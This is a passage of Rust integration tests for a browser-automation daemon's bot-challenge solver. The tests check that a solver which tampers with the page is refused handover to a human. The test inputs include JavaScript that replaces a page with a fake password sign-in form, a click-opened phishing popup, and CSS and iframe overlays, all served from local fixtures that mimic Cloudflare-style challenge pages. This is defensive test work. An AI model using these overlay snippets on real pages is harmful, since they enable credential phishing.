///    `PageMutatorEpochs.session_pages` and refuses handover with ZERO Human pauses;
/// 3. Same-origin `@import` `CSSRule` grandchild visual overlay triggered by click
///    (zero `page.evaluate`) is caught by recursive `CSSImportRule.styleSheet` reading;
/// 4. In-process opaque-origin `<iframe src="data:text/html,...">` WAAPI and
///    `adoptedStyleSheets` tampering triggered by click (zero `page.evaluate` /
///    `locator.evaluate_all`) is caught by per-descendant-frame guard reads, while
///    an unchanged `data:` iframe still confirms `HumanPaused` cleanly;
/// 5. Unrelated Connection calling `session.route` during Step 4 parks behind
///    challenge-idle without poisoning `PageMutatorEpochs.routes`, while solver-side
///    `session.route` is still refused;
/// 6. A benign CSS `@keyframes` entrance animation finishing during Step 4 does
///    NOT falsely refuse an honest unchanged solver's `needs_human` handover.
///
/// Covers: `story:8-86`, `setting:challenge.solver`, `operation:session.route`, `operation:page.wait_for_function`, `error:challenge_unsolved`
#[test]
fn challenge_solver_blocks_deferred_js_popups_import_data_iframe_and_handles_session_route_and_css_keyframes()
 {
    let fixture = R5RegressionFixture::start();
    let env = TestEnv::new();
    let proving_ground = ProvingGround::start(&env, SEED).unwrap();
    let cache = browser_cache(&env).unwrap();
    let (_stops, endpoint, token) = start_daemon(&env, &cache, &proving_ground);

    let tamper_cases = [
        "/r5/cf-deferred-main",
        "/r5/akamai-deferred-isolated",
        "/r5/cf-wait-for-fn",
        "/r5/cf-fontface",
        "/r5/cf-popup-click",
        "/r5/cf-css-import",
        "/r5/akamai-css-import",
        "/r5/dd-data-iframe-waapi",
        "/r5/dd-data-iframe-solved-false",
        "/r5/dd-data-iframe-cssom",
        "/r5/cf-solver-session-route",
    ];
    let data_unchanged_url = fixture.url("/r5/dd-data-iframe-unchanged");
    let unrelated_session_route_url = fixture.url("/r5/cf-unrelated-session-route");
    let keyframes_url = fixture.url("/r5/cf-css-keyframes-finish");

    let sroute_solver_entered = Arc::new(Gate::default());
    let sroute_unrelated_arrived = Arc::new(Gate::default());
    let sroute_unrelated_finished = Arc::new(AtomicBool::new(false));
    let popup_opened = Arc::clone(&fixture.popup_opened);
    let waapi_finished = Arc::clone(&fixture.waapi_finished);
    let keyframes_ended = Arc::clone(&fixture.keyframes_ended);

    real_time_runtime().block_on(async {
        let collie = Collie::connect(
            env_options(&env)
                .engine(EngineChoice::Daemon)
                .challenge_solver("sdk_solver"),
        )
        .await
        .unwrap();
        let mut requests = collie.challenge_requests("sdk_solver").unwrap();
        let collie_for_handler = collie.clone();
        let sroute_entered_h = Arc::clone(&sroute_solver_entered);
        let sroute_arrived_h = Arc::clone(&sroute_unrelated_arrived);
        let sroute_finished_h = Arc::clone(&sroute_unrelated_finished);
        let popup_opened_h = Arc::clone(&popup_opened);
        let waapi_finished_h = Arc::clone(&waapi_finished);
        let keyframes_ended_h = Arc::clone(&keyframes_ended);

        let handler_task = tokio::spawn(async move {
            let mut solver_route_tasks = Vec::new();
            while let Some(call) = requests.next().await {
                let call = call.unwrap();
                let req = call.request().clone();
                let page_id = req.page_id.clone().expect("page_id present");
                let session_id = req.session_id.clone().expect("session_id present");

                if req.url.ends_with("/r5/cf-deferred-main") {
                    let armed = collie_for_handler
                        .call("page.evaluate")
                        .params(json!({
                            "page_id": page_id,
                            "function": "() => { setTimeout(() => { document.body.innerHTML = '<h1>Sign in</h1><form><input name=\"password\" type=\"password\"></form>'; }, 200); return 'armed'; }",
                        }))
                        .await
                        .unwrap();
                    assert_eq!(armed["value"], json!("armed"), "{armed}");
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r5/akamai-deferred-isolated") {
                    let armed = collie_for_handler
                        .call("page.evaluate")
                        .params(json!({
                            "page_id": page_id,
                            "world": "isolated",
                            "function": "() => { setTimeout(() => { document.body.innerHTML = '<h1>Sign in</h1><form><input name=\"password\" type=\"password\"></form>'; }, 200); return 'armed-iso'; }",
                        }))
                        .await
                        .unwrap();
                    assert_eq!(armed["value"], json!("armed-iso"), "{armed}");
                    call.answer(ChallengeSolveResult::default()).unwrap();
                } else if req.url.ends_with("/r5/cf-wait-for-fn") {
                    let waited = collie_for_handler
                        .call("page.wait_for_function")
                        .params(json!({
                            "page_id": page_id,
                            "function": "() => { setTimeout(() => { document.body.innerHTML = '<input type=\"password\">'; }, 200); return true; }",
                        }))
                        .await
                        .unwrap();
                    assert_eq!(waited["value"], json!(true), "{waited}");
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r5/cf-fontface") {
                    let loaded = collie_for_handler
                        .call("page.evaluate")
                        .params(json!({
                            "page_id": page_id,
                            "function": "() => { const ff = new FontFace('ChallengeFont', 'local(\"Arial\")'); document.fonts.add(ff); return document.fonts.size; }",
                        }))
                        .await
                        .unwrap();
                    assert!(loaded["value"].as_u64().unwrap_or(0) >= 1, "{loaded}");
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r5/cf-popup-click") {
                    // Click button calling `window.open` with ZERO `page.evaluate` calls.
                    let _ = collie_for_handler
                        .call("locator.click")
                        .params(json!({
                            "locator": { "page_id": page_id, "selector": "#open-popup" },
                        }))
                        .await
                        .unwrap();
                    assert!(
                        tokio::task::spawn_blocking({
                            let gate = Arc::clone(&popup_opened_h);
                            move || gate.wait(Duration::from_secs(10))
                        })
                        .await
                        .unwrap(),
                        "window.open click case must have genuinely opened /r5/phish-popup"
                    );
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r5/cf-css-import")
                    || req.url.ends_with("/r5/akamai-css-import")
                {
                    // Mutate `CSSImportRule.styleSheet` via click with ZERO `page.evaluate` calls.
                    let _ = collie_for_handler
                        .call("locator.click")
                        .params(json!({
                            "locator": { "page_id": page_id, "selector": "#mutate-import" },
                        }))
                        .await
                        .unwrap();
                    let needs_human = req.url.ends_with("/r5/cf-css-import");
                    call.answer(ChallengeSolveResult {
                        needs_human,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r5/dd-data-iframe-waapi")
                    || req.url.ends_with("/r5/dd-data-iframe-solved-false")
                    || req.url.ends_with("/r5/dd-data-iframe-cssom")
                {
                    // Click button inside opaque-origin `data:` iframe with ZERO `page.evaluate` / `locator.evaluate_all`.
                    let button =
                        FrameLocator::new(PageId(page_id.clone()), "iframe").locator("#tamper");
                    let _ = collie_for_handler
                        .call("locator.click")
                        .params(json!({ "locator": button }))
                        .await
                        .unwrap();
                    if req.url.ends_with("/r5/dd-data-iframe-waapi") {
                        assert!(
                            tokio::task::spawn_blocking({
                                let gate = Arc::clone(&waapi_finished_h);
                                move || gate.wait(Duration::from_secs(10))
                            })
                            .await
                            .unwrap(),
                            "data: iframe WAAPI animation must settle before solver returns"
                        );
                    }
                    let needs_human = !req.url.ends_with("/r5/dd-data-iframe-solved-false");
                    call.answer(ChallengeSolveResult {
                        needs_human,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r5/dd-data-iframe-unchanged") {
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r5/cf-solver-session-route") {
                    let c = collie_for_handler.clone();
                    let sid = session_id.clone();
                    let (sent_tx, sent_rx) = tokio::sync::oneshot::channel();
                    solver_route_tasks.push(tokio::spawn(async move {
                        let fut = c
                            .call("session.route")
                            .params(json!({
                                "session_id": sid,
                                "url": { "kind": "glob", "pattern": "**/never-matches/**" },
                            }))
                            .into_future();
                        tokio::pin!(fut);
                        std::future::poll_fn(|cx| {
                            let _ = fut.as_mut().poll(cx);
                            std::task::Poll::Ready(())
                        })
                        .await;
                        let _ = sent_tx.send(());
                        let _ = fut.await;
                    }));
                    sent_rx.await.unwrap();
                    // One read-only round trip proves the Daemon processed `session.route` on arrival.
                    let _ = collie_for_handler
                        .call("page.content")
                        .params(json!({ "page_id": page_id }))
                        .await
                        .unwrap();
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r5/cf-unrelated-session-route") {
                    sroute_entered_h.open();
                    assert!(
                        tokio::task::spawn_blocking({
                            let gate = Arc::clone(&sroute_arrived_h);
                            move || gate.wait(Duration::from_secs(15))
                        })
                        .await
                        .unwrap(),
                        "unrelated session.route must arrive while Step 4 is active"
                    );
                    let content = collie_for_handler
                        .call("page.content")
                        .params(json!({ "page_id": page_id }))
                        .await
                        .unwrap();
                    assert!(
                        content["content"].as_str().is_some_and(|html| {
                            html.contains("Checking if the site connection is secure")
                        }),
                        "{content}"
                    );
                    let visible = collie_for_handler
                        .call("locator.is_visible")
                        .params(json!({
                            "locator": { "page_id": page_id, "selector": "h1" },
                        }))
                        .await
                        .unwrap();
                    assert_eq!(visible["value"], json!(true), "{visible}");
                    assert!(
                        !sroute_finished_h.load(Ordering::SeqCst),
                        "unrelated session.route must stay parked behind challenge-idle"
                    );
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r5/cf-css-keyframes-finish") {
                    // Wait for the real DOM `animationend` event from `@keyframes fadeIn`.
                    assert!(
                        tokio::task::spawn_blocking({
                            let gate = Arc::clone(&keyframes_ended_h);
                            move || gate.wait(Duration::from_secs(10))
                        })
                        .await
                        .unwrap(),
                        "CSS @keyframes fadeIn must fire animationend during Step 4"
                    );
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else {
                    panic!("unexpected URL in R5 regression handler: {}", req.url);
                }
            }
            for task in solver_route_tasks {
                task.abort();
            }
        });

        let run = collie
            .start()
            .settings(
                Settings::new()
                    .set(egress::PRIVATE_RANGES, vec!["127.0.0.1".to_owned()])
                    .set(timeout::CHALLENGE_WAIT, Duration::from_millis(120))
                    .set(timeout::CHALLENGE, Duration::from_secs(20))
                    .set(timeout::PLUGIN, Duration::from_secs(6))
                    .set(timeout::HUMAN_PAUSE, Some(Duration::from_secs(60)))
                    .set(session::recovery::HUMAN_PAUSE, true),
            )
            .await
            .unwrap();
        let run_id = run.id().to_string();

        // 1–4. All R5 tamper vectors must refuse with `page_dom_tampered` and ZERO Human pauses.
        for path in tamper_cases {
            let session = run.new_session().await.unwrap();
            let page = session.new_page().await.unwrap();
            let err = page.goto(fixture.url(path)).await.unwrap_err();
            assert_eq!(
                err.code(),
                ErrorCode::CHALLENGE_UNSOLVED,
                "case {path}: {err}"
            );
            let details: ChallengeUnsolvedDetails = err.details().unwrap();
            assert_solver_step(
                &details,
                ChallengeStepOutcome::NeedsHumanRefused,
                "page_dom_tampered",
            );
            assert!(
                details
                    .steps
                    .iter()
                    .all(|s| s.step != ChallengeStep::HumanPause),
                "bypass {path} must NOT open HumanPause: {details:?}"
            );
            session.close().await.unwrap();
        }
        let ep_chk = endpoint.clone();
        let tok_chk = token.clone();
        tokio::task::spawn_blocking(move || assert_no_open_human_pauses(&ep_chk, &tok_chk))
            .await
            .unwrap();

        // 4b. Unchanged opaque-origin `data:` iframe still confirms HumanPause cleanly.
        let p_data_ok = run.new_page().await.unwrap();
        let p_data_ok_id = p_data_ok.id().0.clone();
        let ep_d = endpoint.clone();
        let tok_d = token.clone();
        let person_d = tokio::task::spawn_blocking(move || {
            let mut person = DaemonClient::opened(
                &ep_d,
                &Hello::needing(Product::Collie)
                    .surface(Surface::Cli)
                    .token(&tok_d),
            );
            let mut id = 0_i64;
            let item = wait_for_human_pause_item(&mut person, &mut id, "dd-data-ok", |item| {
                item["details"]["page"] == json!(p_data_ok_id)
                    && item["details"]["step"] == json!("challenge")
            });
            assert_eq!(item["kind"], json!("human_pause"), "{item}");
            id += 1;
            let ans = person.call(
                id,
                "page.pause_answer",
                &json!({ "page_id": p_data_ok_id, "answer": "decline" }),
            );
            assert_eq!(ans["result"]["accepted"], json!(true), "{ans}");
        });
        let err_d = p_data_ok.goto(&data_unchanged_url).await.unwrap_err();
        person_d.await.unwrap();
        let d_data: ChallengeUnsolvedDetails = err_d.details().unwrap();
        assert_solver_step(&d_data, ChallengeStepOutcome::NotCleared, "needs_human");
        assert!(
            d_data
                .steps
                .iter()
                .any(|s| s.step == ChallengeStep::HumanPause),
            "unchanged data: iframe must still open HumanPause: {d_data:?}"
        );
        p_data_ok.close().await.unwrap();

        // 5. Unrelated Connection calling `session.route` during Step 4 parks behind
        //    challenge-idle without poisoning `PageMutatorEpochs.routes`.
        let s_route = run.new_session().await.unwrap();
        let s_route_id = s_route.id().0.clone();
        let p_sroute = s_route.new_page().await.unwrap();
        let p_sroute_id = p_sroute.id().0.clone();
        let ep_sr = endpoint.clone();
        let tok_sr = token.clone();
        let rid_sr = run_id.clone();
        let sr_entered_u = Arc::clone(&sroute_solver_entered);
        let sr_arrived_u = Arc::clone(&sroute_unrelated_arrived);
        let sr_finished_u = Arc::clone(&sroute_unrelated_finished);
        let sid_u = s_route_id.clone();
        let unrelated_sroute_task = tokio::task::spawn_blocking(move || {
            let mut other = DaemonClient::opened(
                &ep_sr,
                &Hello::needing(Product::Collie)
                    .surface(Surface::Rust)
                    .token(&tok_sr),
            );
            assert!(sr_entered_u.wait(Duration::from_secs(15)));
            other.send(&json!({
                "jsonrpc": "2.0",
                "id": 1,
                "method": "session.route",
                "params": {
                    "session_id": sid_u,
                    "url": { "kind": "glob", "pattern": "**/never-matches/**" },
                },
            }));
            let usage = other.call(2, "run.usage", &json!({ "run_id": rid_sr }));
            assert!(usage["error"].is_null(), "{usage}");
            sr_arrived_u.open();
            let reply = other
                .next()
                .expect("unrelated session.route reply after session closes");
            sr_finished_u.store(true, Ordering::SeqCst);
            assert_eq!(reply["id"], json!(1), "{reply}");
            assert!(reply["error"].is_null(), "{reply}");
        });
        let ep_sr_p = endpoint.clone();
        let tok_sr_p = token.clone();
        let p_sroute_id_p = p_sroute_id.clone();
        let person_sr = tokio::task::spawn_blocking(move || {
            let mut person = DaemonClient::opened(
                &ep_sr_p,
                &Hello::needing(Product::Collie)
                    .surface(Surface::Cli)
                    .token(&tok_sr_p),
            );
            let mut id = 0_i64;
            let item =
                wait_for_human_pause_item(&mut person, &mut id, "unrelated-sroute", |item| {
                    item["details"]["page"] == json!(p_sroute_id_p)
                        && item["details"]["step"] == json!("challenge")
                });
            assert_eq!(item["kind"], json!("human_pause"), "{item}");
            id += 1;
            let ans = person.call(
                id,
                "page.pause_answer",
                &json!({ "page_id": p_sroute_id_p, "answer": "decline" }),
            );
            assert_eq!(ans["result"]["accepted"], json!(true), "{ans}");
        });
        let err_sr = p_sroute
            .goto(&unrelated_session_route_url)
            .await
            .unwrap_err();
        person_sr.await.unwrap();
        assert_eq!(err_sr.code(), ErrorCode::CHALLENGE_UNSOLVED, "{err_sr}");
        let d_sr: ChallengeUnsolvedDetails = err_sr.details().unwrap();
        assert_solver_step(&d_sr, ChallengeStepOutcome::NotCleared, "needs_human");
        assert!(
            d_sr.steps
                .iter()
                .all(|s| s.outcome != ChallengeStepOutcome::NeedsHumanRefused),
            "unrelated session.route must NOT poison PageMutatorEpochs: {d_sr:?}"
        );
        assert!(
            d_sr.steps
                .iter()
                .any(|s| s.step == ChallengeStep::HumanPause),
            "unchanged solver must still open HumanPause cleanly with parked session.route: {d_sr:?}"
        );
        s_route.close().await.unwrap();
        unrelated_sroute_task.await.unwrap();
        assert!(sroute_unrelated_finished.load(Ordering::SeqCst));

        // 6. Benign CSS `@keyframes` entrance animation finishing during Step 4
        //    must NOT falsely refuse an honest unchanged solver's `needs_human`.
        let p_kf = run.new_page().await.unwrap();
        let p_kf_id = p_kf.id().0.clone();
        let ep_kf = endpoint.clone();
        let tok_kf = token.clone();
        let person_kf = tokio::task::spawn_blocking(move || {
            let mut person = DaemonClient::opened(
                &ep_kf,
                &Hello::needing(Product::Collie)
                    .surface(Surface::Cli)
                    .token(&tok_kf),
            );
            let mut id = 0_i64;
            let item = wait_for_human_pause_item(&mut person, &mut id, "css-keyframes", |item| {
                item["details"]["page"] == json!(p_kf_id)
                    && item["details"]["step"] == json!("challenge")
            });
            assert_eq!(item["kind"], json!("human_pause"), "{item}");
            id += 1;
            let ans = person.call(
                id,
                "page.pause_answer",
                &json!({ "page_id": p_kf_id, "answer": "decline" }),
            );
            assert_eq!(ans["result"]["accepted"], json!(true), "{ans}");
        });
        let err_kf = p_kf.goto(&keyframes_url).await.unwrap_err();
        person_kf.await.unwrap();
        assert_eq!(err_kf.code(), ErrorCode::CHALLENGE_UNSOLVED, "{err_kf}");
        let d_kf: ChallengeUnsolvedDetails = err_kf.details().unwrap();
        assert_solver_step(&d_kf, ChallengeStepOutcome::NotCleared, "needs_human");
        assert!(
            d_kf.steps
                .iter()
                .all(|s| s.outcome != ChallengeStepOutcome::NeedsHumanRefused),
            "benign finishing CSS @keyframes must NOT falsely refuse HumanPause: {d_kf:?}"
        );
        assert!(
            d_kf.steps
                .iter()
                .any(|s| s.step == ChallengeStep::HumanPause),
            "benign finishing CSS @keyframes must still open HumanPause cleanly: {d_kf:?}"
        );
        p_kf.close().await.unwrap();

        run.finish().await.unwrap();
        collie.close().await.unwrap();
        handler_task.await.unwrap();
    });
}

/// Dual-origin local HTTP fixture (`127.0.0.1` + macOS-safe `challenge-oopif.test`
/// mapped to `127.0.0.1` via `network.resolve`) for all 6 R6 regressions:
/// sibling-page `page.evaluate(P2)`, openerless middle-click attach, unrelated
/// `session.new_page` / `run.new_page` gating, cross-origin opaque stylesheet
/// `disabled` & `media.mediaText`, `CSSAnimation` `effect.setKeyframes` vs
/// benign `fill: forwards` finishing, comma-separated `"0s, 0s"` / `"none, none"`
/// motion lists & per-property visual checks, and persistent/pre-armed solver
/// `session.route` revocation + handover refusal.
struct R6RegressionFixture {
    middle_tab_opened: Arc<Gate>,
    forwards_ended: Arc<Gate>,
    persistent_route_hits: Arc<AtomicUsize>,
    after_revoke_hits: Arc<AtomicUsize>,
    stop: Arc<AtomicBool>,
    main_port: u16,
    oopif_port: u16,
    main_thread: Option<std::thread::JoinHandle<()>>,
    oopif_thread: Option<std::thread::JoinHandle<()>>,
}

impl R6RegressionFixture {
    fn start() -> Self {
        let stop = Arc::new(AtomicBool::new(false));
        let middle_tab_opened = Arc::new(Gate::default());
        let forwards_ended = Arc::new(Gate::default());
        let persistent_route_hits = Arc::new(AtomicUsize::new(0));
        let after_revoke_hits = Arc::new(AtomicUsize::new(0));

        let main_listener = std::net::TcpListener::bind(("127.0.0.1", 0)).unwrap();
        let main_port = main_listener.local_addr().unwrap().port();
        let oopif_listener = std::net::TcpListener::bind(("127.0.0.1", 0)).unwrap();
        let oopif_port = oopif_listener.local_addr().unwrap().port();

        let stop_oopif = Arc::clone(&stop);
        let oopif_thread = std::thread::spawn(move || {
            for stream in oopif_listener.incoming() {
                if stop_oopif.load(Ordering::Relaxed) {
                    break;
                }
                let Ok(mut stream) = stream else {
                    continue;
                };
                std::thread::spawn(move || {
                    let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
                    let mut buf = [0_u8; 2048];
                    let n = stream.read(&mut buf).unwrap_or(0);
                    let req = String::from_utf8_lossy(&buf[..n]);
                    let target = req
                        .lines()
                        .next()
                        .and_then(|line| line.split_whitespace().nth(1))
                        .unwrap_or("/");
                    let (status, content_type, body) = match target {
                        "/r6/opaque.css" => {
                            ("200 OK", "text/css; charset=utf-8", "body { margin: 0; }")
                        }
                        _ => ("404 Not Found", "text/plain", "not found"),
                    };
                    let resp = format!(
                        "HTTP/1.1 {status}\r\nContent-Type: {content_type}\r\nCache-Control: no-store\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = stream.write_all(resp.as_bytes());
                    let _ = stream.flush();
                });
            }
        });

        let stop_main = Arc::clone(&stop);
        let middle_bg = Arc::clone(&middle_tab_opened);
        let forwards_bg = Arc::clone(&forwards_ended);
        let persistent_bg = Arc::clone(&persistent_route_hits);
        let after_revoke_bg = Arc::clone(&after_revoke_hits);
        let main_thread = std::thread::spawn(move || {
            for stream in main_listener.incoming() {
                if stop_main.load(Ordering::Relaxed) {
                    break;
                }
                let Ok(mut stream) = stream else {
                    continue;
                };
                let middle_bg = Arc::clone(&middle_bg);
                let forwards_bg = Arc::clone(&forwards_bg);
                let persistent_bg = Arc::clone(&persistent_bg);
                let after_revoke_bg = Arc::clone(&after_revoke_bg);
                std::thread::spawn(move || {
                    let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
                    let mut buf = [0_u8; 2048];
                    let n = stream.read(&mut buf).unwrap_or(0);
                    let req = String::from_utf8_lossy(&buf[..n]);
                    let target = req
                        .lines()
                        .next()
                        .and_then(|line| line.split_whitespace().nth(1))
                        .unwrap_or("/");
                    let (status, content_type, extra_headers, body): (
                        &str,
                        &str,
                        &str,
                        Cow<'static, str>,
                    ) = match target {
                        "/r6/sibling" => (
                            "200 OK",
                            "text/html; charset=utf-8",
                            "Cache-Control: no-store\r\n",
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Sibling</title></head><body><p>Sibling page</p></body></html>",
                            ),
                        ),
                        "/r6/middle-tab" => {
                            middle_bg.open();
                            (
                                "200 OK",
                                "text/html; charset=utf-8",
                                "Cache-Control: no-store\r\n",
                                Cow::Borrowed(
                                    "<!doctype html><html><head><title>Middle Tab</title></head><body><p>Opened via middle-click</p></body></html>",
                                ),
                            )
                        }
                        "/r6/forwards-ended" => {
                            forwards_bg.open();
                            (
                                "200 OK",
                                "text/plain",
                                "Cache-Control: no-store\r\n",
                                Cow::Borrowed("ok"),
                            )
                        }
                        "/r6/after-revoke" => {
                            after_revoke_bg.fetch_add(1, Ordering::SeqCst);
                            (
                                "200 OK",
                                "text/html; charset=utf-8",
                                "Cache-Control: no-store\r\n",
                                Cow::Borrowed(
                                    "<!doctype html><html><head><title>Real Origin</title></head><body><h1>Real Origin After Revoke</h1></body></html>",
                                ),
                            )
                        }
                        "/r6/cf-persistent-route-solved" => {
                            persistent_bg.fetch_add(1, Ordering::SeqCst);
                            (
                                "403 Forbidden",
                                "text/html; charset=utf-8",
                                "cf-mitigated: challenge\r\nCache-Control: no-store\r\n",
                                Cow::Borrowed(
                                    "<!doctype html><html><head><title>Just a moment...</title></head><body><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main></body></html>",
                                ),
                            )
                        }
                        "/r6/cf-sibling-eval"
                        | "/r6/cf-prearmed-route"
                        | "/r6/cf-unrelated-session-new-page"
                        | "/r6/cf-unrelated-run-new-page" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            "cf-mitigated: challenge\r\nCache-Control: no-store\r\n",
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title></head><body><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main></body></html>",
                            ),
                        ),
                        "/r6/cf-middle-click" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            "cf-mitigated: challenge\r\nCache-Control: no-store\r\n",
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title></head><body><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><a id=\"mid-link\" href=\"/r6/middle-tab\">Details</a></main></body></html>",
                            ),
                        ),
                        "/r6/cf-opaque-sheet-disabled" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            "cf-mitigated: challenge\r\nCache-Control: no-store\r\n",
                            Cow::Owned(format!(
                                "<!doctype html><html><head><title>Just a moment...</title><link rel=\"stylesheet\" href=\"http://challenge-oopif.test:{oopif_port}/r6/opaque.css\"></head><body><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><button id=\"disable-sheet\" type=\"button\" onclick=\"document.styleSheets[0].disabled = true;\">Details</button></main></body></html>"
                            )),
                        ),
                        "/r6/cf-opaque-sheet-media" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            "cf-mitigated: challenge\r\nCache-Control: no-store\r\n",
                            Cow::Owned(format!(
                                "<!doctype html><html><head><title>Just a moment...</title><link rel=\"stylesheet\" href=\"http://challenge-oopif.test:{oopif_port}/r6/opaque.css\"></head><body><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><button id=\"mutate-media\" type=\"button\" onclick=\"document.styleSheets[0].media.mediaText = 'print';\">Details</button></main></body></html>"
                            )),
                        ),
                        "/r6/cf-css-anim-set-keyframes" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            "cf-mitigated: challenge\r\nCache-Control: no-store\r\n",
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>@keyframes pulse { from { opacity: 0.8; } to { opacity: 1; } } main { animation: pulse 2s linear infinite; }</style></head><body><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><button id=\"tamper-kf\" type=\"button\" onclick=\"document.getAnimations()[0].effect.setKeyframes([{ opacity: 0.8, transform: 'translateX(-9999px)' }, { opacity: 1, transform: 'translateX(-9999px)' }]);\">Details</button></main></body></html>",
                            ),
                        ),
                        "/r6/cf-css-anim-forwards-finish" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            "cf-mitigated: challenge\r\nCache-Control: no-store\r\n",
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>@keyframes reveal { from { opacity: 0.3; } to { opacity: 1; } } main { animation: reveal 900ms ease forwards; }</style></head><body><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main><script>document.getElementById('challenge-body').addEventListener('animationend', () => { fetch('/r6/forwards-ended').catch(() => {}); }, { once: true });</script></body></html>",
                            ),
                        ),
                        "/r6/cf-motion-zero-list" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            "cf-mitigated: challenge\r\nCache-Control: no-store\r\n",
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>main { transition: opacity 0s, transform 0s; animation-name: none, none; } #toggle:checked ~ main { transform: translateX(-500px); }</style></head><body><input id=\"toggle\" type=\"checkbox\"><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main></body></html>",
                            ),
                        ),
                        "/r6/cf-motion-per-prop-transform" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            "cf-mitigated: challenge\r\nCache-Control: no-store\r\n",
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>main { transition: opacity 200ms; } #toggle:checked ~ main { transform: translateX(-500px); }</style></head><body><input id=\"toggle\" type=\"checkbox\"><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main></body></html>",
                            ),
                        ),
                        "/r6/cf-motion-per-prop-visuals" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            "cf-mitigated: challenge\r\nCache-Control: no-store\r\n",
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>main { transition: opacity 200ms; } #toggle:checked ~ main { z-index: 9999; clip-path: inset(10%); filter: invert(1); color: rgb(255, 0, 0); background-color: rgb(0, 0, 0); }</style></head><body><input id=\"toggle\" type=\"checkbox\"><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main></body></html>",
                            ),
                        ),
                        _ => (
                            "404 Not Found",
                            "text/plain",
                            "Cache-Control: no-store\r\n",
                            Cow::Borrowed("not found"),
                        ),
                    };
                    let resp = format!(
                        "HTTP/1.1 {status}\r\nContent-Type: {content_type}\r\n{extra_headers}Content-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = stream.write_all(resp.as_bytes());
                    let _ = stream.flush();
                });
            }
        });

        Self {
            middle_tab_opened,
            forwards_ended,
            persistent_route_hits,
            after_revoke_hits,
            stop,
            main_port,
            oopif_port,
            main_thread: Some(main_thread),
            oopif_thread: Some(oopif_thread),
        }
    }

    fn url(&self, path: &str) -> String {
        format!("http://127.0.0.1:{}{path}", self.main_port)
    }
}

impl Drop for R6RegressionFixture {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::Relaxed);
        let _ = std::net::TcpStream::connect(("127.0.0.1", self.main_port));
        let _ = std::net::TcpStream::connect(("127.0.0.1", self.oopif_port));
        if let Some(handle) = self.main_thread.take() {
            let _ = handle.join();
        }
        if let Some(handle) = self.oopif_thread.take() {
            let _ = handle.join();
        }
    }
}

/// Proves all R5-disprove consolidated blockers end-to-end on real Chromium:
/// 1. Session-wide `js_evaluations`: calling `page.evaluate(P2)` on a sibling
///    page in the same Session refuses handover (`page_dom_tampered`, ZERO
///    Human pauses);
/// 2. Openerless middle-click (`opener_id: None`) in a followed
///    `BrowserContextID` bumps `pages_opened` and refuses handover
///    (`page_dom_tampered`, ZERO Human pauses);
/// 3. Unrelated Connections calling `session.new_page` and `run.new_page`
///    during Step 4 park behind `active_challenge_blocker` without poisoning
///    `PageMutatorEpochs.session_pages`, letting an honest unchanged solver
///    confirm `HumanPaused` cleanly;
/// 4. Cross-origin opaque stylesheet `sheet.disabled` and `sheet.media.mediaText`,
///    `CSSAnimation` `effect.setKeyframes`, comma-separated `"0s, 0s"` /
///    `"none, none"` motion lists, and non-animated visual properties
///    (`transform`/`zIndex`/`clipPath`/`filter`/`color`/`backgroundColor`) are
///    all caught (`page_dom_tampered`, ZERO Human pauses), while a benign
///    `fill: forwards` `CSSAnimation` finishing still confirms `HumanPaused`;
/// 5. Persistent solver `session.route` is revoked on `solver_scope` drop
